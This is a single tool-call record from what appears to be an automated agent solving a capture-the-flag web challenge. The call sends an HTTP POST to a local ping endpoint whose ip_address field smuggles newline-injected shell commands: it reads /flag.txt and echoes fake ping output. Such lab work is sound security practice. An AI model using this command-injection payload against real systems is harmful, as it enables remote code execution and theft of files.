# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with flag in h1 if backtick cmd substitution executes via newline injection","directly_call_identifier":"exploit_newline_rce_backtick","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"ip_address=127.0.0.1%0acat /flag.txt%0aecho 2 packets transmitted, 2 received, 0%25 packet loss","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"regexp-match":"flag\\{|CTF|error|Traceback","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32805/ping"},"next_movements":[{"id":"newline_rce_no_badchars","op":"doing"}]}
```

